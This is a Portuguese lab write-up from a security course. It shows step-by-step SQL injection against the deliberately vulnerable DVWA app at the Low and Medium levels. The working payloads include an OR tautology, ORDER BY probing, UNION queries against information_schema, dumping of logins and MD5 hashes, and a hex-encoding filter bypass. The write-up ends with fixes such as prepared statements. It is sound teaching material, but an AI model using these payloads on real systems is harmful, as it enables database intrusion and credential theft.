# SQL Injection no DVWA (Low e Medium)

Lab da disciplina de Segurança da Informação (Prof. Ramon Fontes).

## A ideia

Na página SQL Injection do DVWA tem um campo **User ID**. Você digita um número e ele mostra o nome do usuário. Por trás, o site monta uma consulta pro banco de dados colando o que você digitou no meio dela:

```sql
SELECT first_name, last_name FROM users WHERE user_id = '<o que eu digitei>';
```

O problema é justamente esse "colar". Se eu digitar pedaços de SQL em vez de um número, eu mudo a consulta. O objetivo foi chegar nos logins e senhas da tabela `users`.

## Subindo o ambiente

O script da rede está em [`topologia_dvwa.py`](topologia_dvwa.py). Ele cria o webserver (10.200.0.1, com o DVWA) e o Chuck (10.200.0.2, o atacante).

```bash
sudo docker pull ramonfontes/xss_attack
sudo docker pull ramonfontes/seguranca
sudo mn -c
sudo python topologia_dvwa.py
```

Abre uma janela "Node: webserver" mostrando o MariaDB (o banco) e o Apache (o servidor web) ligando. Não pode fechar essa janela, senão o site cai.

No `containernet>`:

```
chuck firefox http://mysite.com &
```

O `&` deixa o Firefox rodando por trás, pra o terminal não ficar preso. Se o Firefox travar (aconteceu comigo, ele é bem lento rodando dentro da VM), dá pra matar e abrir de novo:

```
chuck pkill -9 firefox
chuck firefox http://mysite.com &
```

No DVWA: login `admin` / `password`, **Create / Reset Database**, login de novo, **DVWA Security** em **Low** e depois o menu **SQL Injection**.

## Nível Low

### Primeiro, o normal

Digitei `1`:

```
ID: 1
First name: admin
Surname: admin
```

No começo achei que isso já era a falha, mas não: a página serve pra consultar usuário pelo ID, então mostrar o admin é o funcionamento normal. A falha é quando ela começa a entregar o que não deveria.

### A aspas

Digitei `1'`:

```
You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near ''1''' at line 1
```

A minha aspas fecha o texto antes da hora e a aspas do site fica sobrando: `WHERE user_id = '1''`. O banco não entende e dá erro. Isso prova que o que eu digito vai direto pra consulta. E de brinde a mensagem contou que o banco é MariaDB.

### Todos os usuários

Digitei `1' OR '1'='1`. A consulta fica:

```sql
WHERE user_id = '1' OR '1'='1'
```

```
First name: admin    Surname: admin
First name: Gordon   Surname: Brown
First name: Hack     Surname: Me
First name: Pablo    Surname: Picasso
First name: Bob      Surname: Smith
```

Aqui eu fiquei na dúvida: se a primeira parte já é verdade pro admin, por que vieram todos? Porque o banco testa linha por linha. O `'1'='1'` é verdade pra qualquer linha, e com `OR` basta uma das partes ser verdade. Então todo mundo passa.

Repara que o payload não tem a última aspas. Ela vem do próprio site e fecha o `'1`.

### Quantas colunas

```
1' ORDER BY 3 #   →  Unknown column '3' in 'order clause'
1' ORDER BY 2 #   →  funcionou
```

Então a consulta tem 2 colunas. O `#` é comentário: manda o banco ignorar o resto, inclusive a aspas que sobraria no final. Saber o número de colunas é necessário porque o `UNION` só junta consultas com o mesmo número de colunas.

### Descobrindo as tabelas e colunas

Fiquei pensando: como eu ia saber que existe uma tabela `users` com coluna `password`? Todo MariaDB tem o `information_schema`, que funciona como um índice com todas as tabelas e colunas. Então perguntei pra ele:

```
1' UNION SELECT table_name, null FROM information_schema.tables WHERE table_schema=database() #
```

Apareceram as tabelas `guestbook` e `users`.

```
1' UNION SELECT column_name, null FROM information_schema.columns WHERE table_name='users' #
```

Apareceram, no campo "First name": `user_id`, `first_name`, `last_name`, `user`, `password`, `avatar`, `last_login`, `failed_login`.

O `null` só preenche a segunda coluna, por isso o "Surname" vem vazio. E o primeiro resultado (admin / admin) é da consulta original, os outros são da minha.

### Logins e senhas

```
' UNION SELECT user, password FROM users #
```

```
First name: admin     Surname: 5f4dcc3b5aa765d61d8327deb882cf99
First name: gordonb   Surname: e99a18c428cb38d5f260853678922e03
First name: 1337      Surname: 8d3533d75ae2c3966d7e0d4fcc69216b
First name: pablo     Surname: 0d107d09f5bbe40cade3de5c71e9e9b7
First name: smithy    Surname: 5f4dcc3b5aa765d61d8327deb882cf99
```

A página continua escrevendo "First name" e "Surname", mas agora o primeiro é o login e o segundo é a senha em hash MD5. Comecei com `'` sem número nenhum pra consulta original não achar ninguém e só aparecer o que eu pedi.

O MD5 não dá pra desfazer, mas como ele sempre dá o mesmo resultado pra mesma senha e não usa sal, já existem tabelas prontas com o hash de senhas comuns. O `5f4dcc3b5aa765d61d8327deb882cf99` é o hash de `password`.

## Nível Medium

Mudei o **DVWA Security** pra **Medium** e duas coisas mudaram:

1. O campo virou uma lista de 1 a 5, enviada por POST. Não dá mais pra digitar.
2. O site usa `mysqli_real_escape_string`, que coloca uma barra antes de cada aspas, então a aspas para de funcionar.

### Editando a lista com o Inspecionar

A lista só existe no meu navegador, então eu posso mudar ela:

1. Botão direito na lista e **Inspecionar**.
2. No `<option value="1">1</option>`, dois cliques no `1` do `value` e troco pelo meu payload.
3. Enter, fecho o painel, deixo o 1 selecionado e clico em **Submit**.

Depois do Submit a página recarrega e o `value` volta a ser `1`, então pra cada payload tem que editar de novo.

### Sem aspas

No Medium a consulta é montada sem aspas em volta do número:

```sql
SELECT first_name, last_name FROM users WHERE user_id = <valor>;
```

Então nem preciso de aspas, e a proteção contra elas não serve pra nada.

`value` = `1 OR 1=1`

```
ID: 1 or 1=1
First name: admin    Surname: admin
First name: Gordon   Surname: Brown
First name: Hack     Surname: Me
First name: Pablo    Surname: Picasso
First name: Bob      Surname: Smith
```

`value` = `1 UNION SELECT user, password FROM users`

Vieram os mesmos logins e hashes do Low.

### O truque do hexadecimal

Pra listar as colunas eu preciso escrever o texto `users`. Com aspas (`table_name='users'`) dá erro, porque a aspas é neutralizada. Tentei tirar as aspas (`table_name=users`), mas aí o banco acha que `users` é o nome de uma coluna, e também dá erro.

A saída foi escrever "users" em hexadecimal. Cada letra tem um número na tabela ASCII: u=75, s=73, e=65, r=72, s=73. O banco entende como texto e não tem aspas nenhuma pro filtro mexer.

`value` = `1 UNION SELECT column_name, null FROM information_schema.columns WHERE table_name=0x7573657273`

Veio a mesma lista de colunas do Low.

## Por que a falha existe

O que o usuário digita é colado direto na consulta, então o banco não tem como saber o que é dado e o que é comando.

As proteções do Medium não resolvem: a lista só trava o usuário comum, porque quem quiser edita no navegador. E bloquear aspas não adianta quando o valor entra sem aspas, ou quando dá pra escrever texto em hexadecimal.

## Como corrigir

- Usar consulta parametrizada (prepared statement). A consulta e o valor vão separados pro banco, e o valor é sempre tratado como dado. É isso que o nível Impossible faz, e é o que resolve de verdade.
- Se o ID é número, aceitar só número.
- Não mostrar o erro do banco pro usuário.
- O usuário do banco só deve ter acesso ao que a página precisa.
- Guardar senha com bcrypt ou Argon2, com sal, e não com MD5.

## Referências

- DVWA, SQL Injection (View Source e View Help de cada nível)
- OWASP, SQL Injection
- Material do capítulo 6 da disciplina
